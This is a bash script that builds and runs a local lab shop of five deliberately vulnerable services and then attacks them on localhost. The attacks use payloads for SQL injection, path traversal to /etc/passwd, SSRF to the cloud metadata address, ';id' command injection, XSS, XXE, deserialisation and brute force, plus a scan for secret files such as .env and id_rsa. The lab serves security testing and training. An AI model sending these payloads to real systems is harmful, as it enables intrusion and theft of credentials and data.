#!/usr/bin/env bash
# lab.sh - build, run and attack the lab shop: five intentionally vulnerable services, one per language,
# running directly on Ubuntu (WSL or a VM), no Docker.
#
#   ./lab.sh setup     install the runtimes (Ubuntu 22.04/24.04; asks for sudo)
#   ./lab.sh build     install each service's dependencies and build it
#   ./lab.sh start     start the five services (127.0.0.1:8101-8105)
#   ./lab.sh status    which services answer
#   ./lab.sh checkout  one purchase that crosses all five services
#   ./lab.sh traffic   ordinary use: browsing, sign-ins, purchases (N=20 rounds)
#   ./lab.sh attack    the attacks: injection, traversal, SSRF, brute force, ... against every service
#   ./lab.sh logs <service>   follow one service's log
#   ./lab.sh stop      stop them
#
# Services: storefront-node 8101 -> catalog-python 8102 -> orders-go 8103 -> payments-java 8104 -> accounts-dotnet 8105
# They bind 127.0.0.1 only (BIND=0.0.0.0 to change that: don't). With WSL, Windows reaches them at http://localhost:8101.
# The attacks only target these five services on this machine, with harmless payloads.
set -uo pipefail
ROOT="$(cd "$(dirname "$0")" && pwd)"
RUN="$ROOT/.lab"; mkdir -p "$RUN"
BIND="${BIND:-127.0.0.1}"
SVCS="storefront-node catalog-python orders-go payments-java accounts-dotnet"
port() { case $1 in storefront-node) echo 8101 ;; catalog-python) echo 8102 ;; orders-go) echo 8103 ;; payments-java) echo 8104 ;; accounts-dotnet) echo 8105 ;; esac; }
url() { echo "http://127.0.0.1:$(port "$1")"; }
say() { printf '\033[1m== %s\033[0m\n' "$*"; }
ok() { printf '  \033[32mok\033[0m %s\n' "$*"; }
bad() { printf '  \033[31m!!\033[0m %s\n' "$*"; }
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 NO_PROXY="127.0.0.1,localhost${NO_PROXY:+,$NO_PROXY}" no_proxy="127.0.0.1,localhost${no_proxy:+,$no_proxy}"

have_pkg() { apt-cache show "$1" >/dev/null 2>&1; }
first_pkg() { for p in "$@"; do have_pkg "$p" && { echo "$p"; return; }; done; }

setup() {
  say "Installing runtimes (sudo)"
  sudo apt-get update -q
  local pkgs="curl git build-essential iputils-ping python3 python3-venv golang-go maven"
  command -v node >/dev/null || pkgs="$pkgs nodejs npm"                   # keep a Node that is already installed
  local java; java=$(first_pkg openjdk-17-jdk-headless openjdk-21-jdk-headless openjdk-25-jdk-headless)
  local dotnet; dotnet=$(first_pkg dotnet-sdk-8.0 dotnet-sdk-9.0 dotnet-sdk-10.0)
  [ -n "$java" ] && pkgs="$pkgs $java" || bad "no OpenJDK package found"
  [ -n "$dotnet" ] && pkgs="$pkgs $dotnet" || bad "no .NET SDK package found (add Microsoft's package feed)"
  sudo apt-get install -y -q $pkgs || { bad "apt failed"; exit 1; }
  for t in node npm python3 java mvn dotnet; do command -v $t >/dev/null && ok "$t $($t --version 2>&1 | head -1)" || bad "$t missing"; done
  command -v go >/dev/null && ok "$(go version)" || bad "go missing"
}

# .NET: build for the SDK that is installed (8, 9 or 10)
tfm() { echo "net$(dotnet --version 2>/dev/null | cut -d. -f1).0"; }

build() {
  say "storefront-node";  (cd "$ROOT/services/storefront-node" && npm install --no-audit --no-fund >/dev/null) && ok built || bad failed
  say "catalog-python";   (cd "$ROOT/services/catalog-python" && python3 -m venv .venv && .venv/bin/pip install -q -r requirements.txt) && ok built || bad failed
  say "orders-go";        (cd "$ROOT/services/orders-go" && GOFLAGS=-mod=mod go build -o orders-go .) && ok built || bad failed
  say "payments-java";    (cd "$ROOT/services/payments-java" && mvn -q -DskipTests package) && ok built || bad failed
  say "accounts-dotnet";  (cd "$ROOT/services/accounts-dotnet" && dotnet build -c Release -v q --nologo -m:1 --disable-build-servers -p:UseSharedCompilation=false -p:LabTfm="$(tfm)" >/dev/null) && ok built || bad failed
}

cmd_of() {
  case $1 in
    storefront-node) echo "node app.js" ;;
    catalog-python)  echo ".venv/bin/python app.py" ;;
    orders-go)       echo "./orders-go" ;;
    payments-java)   echo "java -jar target/payments-java-1.0.0.jar" ;;
    accounts-dotnet) echo "dotnet bin/Release/$(tfm)/accounts-dotnet.dll" ;;
  esac
}

start() {
  for s in $SVCS; do
    if [ -f "$RUN/$s.pid" ] && kill -0 "$(cat "$RUN/$s.pid")" 2>/dev/null; then ok "$s already running"; continue; fi
    # Per-service extra settings (the tiers add instrumentation here): .lab/<service>.env
    ( cd "$ROOT/services/$s" && set -a && { [ -f "$RUN/$s.env" ] && . "$RUN/$s.env"; true; } && set +a &&
      BIND="$BIND" PORT="$(port $s)" nohup $(cmd_of $s) </dev/null >"$RUN/$s.log" 2>&1 & echo $! >"$RUN/$s.pid" )
    ok "$s started (log: .lab/$s.log)"
  done
  sleep 8; status
}

stop() {
  for s in $SVCS; do
    [ -f "$RUN/$s.pid" ] && kill "$(cat "$RUN/$s.pid")" 2>/dev/null && ok "$s stopped"
    rm -f "$RUN/$s.pid"
  done
}

status() {
  for s in $SVCS; do
    if curl -sf -m 3 "$(url $s)/health" >/dev/null; then ok "$s  $(url $s)"; else bad "$s not answering (./lab.sh logs $s)"; fi
  done
}

checkout() { curl -s -m 30 -X POST -H 'Content-Type: application/json' -d "{\"product_id\":${1:-1},\"qty\":${2:-1}}" "$(url storefront-node)/checkout"; echo; }

traffic() {
  local n="${N:-20}"
  say "Ordinary traffic, $n rounds"
  for i in $(seq "$n"); do
    curl -s -o /dev/null "$(url storefront-node)/"; curl -s -o /dev/null "$(url storefront-node)/search?q=lamp"
    curl -s -o /dev/null "$(url catalog-python)/products?sort=price"; curl -s -o /dev/null "$(url catalog-python)/products/$((i % 3 + 1))"
    curl -s -o /dev/null -X POST -H 'Content-Type: application/json' -d '{"username":"alice","password":"correct-horse"}' "$(url storefront-node)/login"
    curl -s -o /dev/null "$(url orders-go)/orders?customer=alice"; curl -s -o /dev/null "$(url payments-java)/payments?status=paid"
    curl -s -o /dev/null "$(url accounts-dotnet)/welcome?name=alice"
    checkout $((i % 3 + 1)) 1 >/dev/null
  done
  ok "done"
}

hit() { # hit <label> <curl args...>: print the status code
  local code; code=$(curl -s -o /dev/null -m 15 -w '%{http_code}' "${@:2}"); printf '  %-46s %s\n' "$1" "$code"
}

attack() {
  local a
  for s in $SVCS; do
    a=$(url $s); say "Attacking $s ($a)"
    for i in $(seq 12); do hit "" -X POST -H 'Content-Type: application/json' -d "{\"username\":\"admin\",\"password\":\"guess$i\"}" "$a/login" >/dev/null; done
    printf '  %-46s %s\n' "brute force: 12 wrong passwords for admin" done
    hit "SQL injection in the sign-in" -X POST -H 'Content-Type: application/json' -d "{\"username\":\"admin' OR '1'='1' --\",\"password\":\"x\"}" "$a/login"
    hit "path traversal to /etc/passwd" "$a/files?name=../../../../../../../../etc/passwd"
    hit "SSRF to the cloud metadata address" "$a/fetch?url=http://169.254.169.254/latest/meta-data/"
    hit "command injection (;id)" "$a/ping?host=127.0.0.1;id"
  done
  say "Attacks for one language each"
  hit "storefront: SQL injection, UNION" "$(url storefront-node)/search?q=x%27%20UNION%20SELECT%201,username,password%20FROM%20users--"
  hit "storefront: reflected XSS" "$(url storefront-node)/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
  hit "storefront: code injection (eval)" "$(url storefront-node)/calc?expr=process.version"
  hit "storefront: prototype pollution" -X POST -H 'Content-Type: application/json' -d '{"paths":["__proto__.isAdmin"],"values":[true]}' "$(url storefront-node)/api/profile"
  hit "storefront: data export, no sign-in" "$(url storefront-node)/admin/users"
  hit "storefront: open redirect" "$(url storefront-node)/go?to=https://example.com"
  hit "catalog: SQL injection in sort" "$(url catalog-python)/products?sort=(SELECT%20password%20FROM%20users)"
  hit "catalog: template injection {{7*7}}" "$(url catalog-python)/hello?name=%7B%7B7*7%7D%7D"
  hit "catalog: data export, no sign-in" "$(url catalog-python)/admin/export"
  hit "orders: SQL injection in the filter" "$(url orders-go)/orders?customer=x%27%20OR%20%271%27=%271"
  hit "orders: stored note XSS" "$(url orders-go)/receipt?data=%7B%22note%22:%22%3Cscript%3Ealert(1)%3C/script%3E%22%7D"
  hit "payments: SQL injection in status" "$(url payments-java)/payments?status=x%27%20OR%201=1--"
  hit "payments: XXE reads /etc/hostname" -X POST -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE c [<!ENTITY x SYSTEM "file:///etc/hostname">]><c>&x;</c>' "$(url payments-java)/invoice"
  hit "payments: Text4Shell-style lookup" "$(url payments-java)/greeting?name=%24%7Benv:USER%7D"
  hit "payments: card numbers, no sign-in" "$(url payments-java)/admin/payments"
  hit "accounts: SQL injection in lookup" "$(url accounts-dotnet)/accounts?username=%27%20OR%201=1--"
  hit "accounts: reflected XSS" "$(url accounts-dotnet)/welcome?name=%3Cscript%3Ealert(1)%3C/script%3E"
  hit "accounts: unsafe deserialisation type" -X POST -H 'Content-Type: application/json' -d '{"$type":"System.Version, System.Private.CoreLib","Major":1,"Minor":2}' "$(url accounts-dotnet)/api/import"
  hit "accounts: admin export, no key" "$(url accounts-dotnet)/admin/accounts"
  say "Scanning: 40 random paths on the storefront"
  for p in .env .git/config wp-login.php admin.php phpinfo.php config.json backup.zip server-status actuator/env .aws/credentials \
           api/v1/users console debug test.php shell.php cgi-bin/test.cgi wp-admin login.jsp manager/html solr/admin \
           .DS_Store web.config robots.txt sitemap.xml xmlrpc.php phpmyadmin adminer.php jenkins/script .svn/entries \
           elmah.axd trace.axd .htaccess id_rsa db.sql dump.sql old index.bak api/swagger.json graphql; do
    curl -s -o /dev/null -m 5 "$(url storefront-node)/$p"
  done
  ok "done"
}

case "${1:-}" in
  setup) setup ;; build) build ;; start) start ;; stop) stop ;; status) status ;;
  checkout) checkout "${2:-1}" "${3:-1}" ;; traffic) traffic ;; attack) attack ;;
  logs) tail -f "$RUN/${2:?which service?}.log" ;;
  restart) stop; start ;;
  *) sed -n '2,20p' "$0" ;;
esac
